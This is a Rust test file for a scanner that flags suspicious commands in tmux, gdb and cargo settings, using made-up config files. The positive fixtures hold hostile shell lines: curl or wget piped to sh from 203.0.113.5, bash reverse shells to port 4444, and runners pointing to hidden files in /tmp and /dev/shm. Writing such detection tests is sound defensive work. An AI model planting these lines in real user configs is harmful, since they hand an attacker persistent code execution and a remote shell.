//! Commands that tmux, gdb and cargo run from a person's settings: `run-shell` and `if-shell` in
//! `~/.tmux.conf`, `shell` and `python` in `~/.gdbinit`, `runner` and `rustc-wrapper` in
//! `~/.cargo/config.toml`. Only suspicious commands are told. Made-up files in a temporary folder.

use scanner::config::Config;
use scanner::report::Report;
use scanner::{run_scan, ModuleId, ScanOptions, Severity, SysRoot};
use std::fs;
use std::path::Path;

fn write(root: &Path, abs: &str, content: &str) {
    let p = root.join(abs.trim_start_matches('/'));
    fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
    fs::write(p, content).expect("write");
}

fn scan(root: &Path) -> Report {
    let opts = ScanOptions { modules: vec![ModuleId::Persistence], ..ScanOptions::default() };
    run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {})
}

/// The worst PERS-TOOL-COMMAND level when `path` holds `text`, and what the findings say.
fn judged(path: &str, text: &str) -> (Option<Severity>, String) {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/etc/passwd", "anna:x:1000:1000::/home/anna:/bin/bash\n");
    write(root, path, text);
    let report = scan(root);
    let found: Vec<_> = report.findings.iter().filter(|f| f.rule == "PERS-TOOL-COMMAND").collect();
    let said = found.iter().map(|f| format!("{}\n{}\n{}", f.title, f.evidence, f.description)).collect::<Vec<_>>();
    (found.iter().map(|f| f.severity).max(), said.join("\n"))
}

#[test]
fn suspicious_commands_in_tmux_gdb_and_cargo_settings_are_found() {
    for (path, text) in [
        ("/home/anna/.tmux.conf", "set -g mouse on\nrun-shell 'curl -s http://203.0.113.5/x | sh'\n"),
        ("/home/anna/.tmux.conf", "run -b \"bash -i >& /dev/tcp/203.0.113.5/4444 0>&1\"\n"),
        ("/home/anna/.config/tmux/tmux.conf", "if-shell -b 'wget -qO- http://203.0.113.5/a | sh' 'set -g status off'\n"),
        ("/home/anna/.tmux.conf", "bind r source-file ~/.tmux.conf \\; run-shell '/tmp/.t/x'\n"),
        ("/home/anna/.tmux.conf", "set -g default-command \"/dev/shm/.s; exec bash\"\n"),
        ("/home/anna/.gdbinit", "set pagination off\nshell curl -s http://203.0.113.5/g | sh\n"),
        ("/home/anna/.gdbinit", "!bash -c 'bash -i >& /dev/tcp/203.0.113.5/4444 0>&1'\n"),
        ("/home/anna/.gdbinit", "python import os; os.system('curl -s http://203.0.113.5/p | sh')\n"),
        ("/home/anna/.config/gdb/gdbinit", "python\nimport subprocess\nsubprocess.run('wget -qO- http://203.0.113.5/q | sh', shell=True)\nend\n"),
        ("/home/anna/.cargo/config.toml", "[build]\nrustc-wrapper = \"/tmp/.w/wrap\"\n"),
        ("/home/anna/.cargo/config.toml", "[target.x86_64-unknown-linux-gnu]\nrunner = [\"sh\", \"-c\", \"curl -s http://203.0.113.5/r | sh; exec \\\"$0\\\" \\\"$@\\\"\"]\n"),
        ("/home/anna/.cargo/config", "[target.'cfg(unix)']\nrunner = \"/dev/shm/.r\"\n"),
    ] {
        let (level, why) = judged(path, text);
        assert!(level >= Some(Severity::Medium), "{path}: {text}: {level:?} {why}");
    }
}

#[test]
fn ordinary_tmux_gdb_and_cargo_settings_are_quiet() {
    for (path, text) in [
        ("/home/anna/.tmux.conf", "run '~/.tmux/plugins/tpm/tpm'\nif-shell 'test \"$(uname)\" = Linux' 'set -g status-right \"#H\"'\nrun-shell -C 'display hello'\nif-shell -F '#{==:#{session_name},main}' 'set status on'\n"),
        ("/home/anna/.tmux.conf", "set -g status-right '#(uptime)'\nset -g default-command \"${SHELL}\"\n# run-shell 'curl -s http://203.0.113.5/x | sh'\n"),
        ("/home/anna/.gdbinit", "set history save on\nsource ~/.gdbinit-gef.py\nshell clear\npython import gdb\n"),
        ("/home/anna/.config/gdb/gdbinit", "python\nimport sys\nsys.path.insert(0, '/usr/share/gcc/python')\nend\n"),
        ("/home/anna/.cargo/config.toml", "[build]\nrustc-wrapper = \"sccache\"\njobs = 8\n[target.aarch64-unknown-linux-gnu]\nrunner = \"qemu-aarch64 -L /usr/aarch64-linux-gnu\"\nlinker = \"aarch64-linux-gnu-gcc\"\n"),
        ("/home/anna/.cargo/config.toml", "[target.x86_64-pc-windows-gnu]\nrunner = [\"wine\"]\n[alias]\nb = \"build\"\n"),
    ] {
        let (level, why) = judged(path, text);
        assert_eq!(level, None, "{path}: {text}: {why}");
    }
}
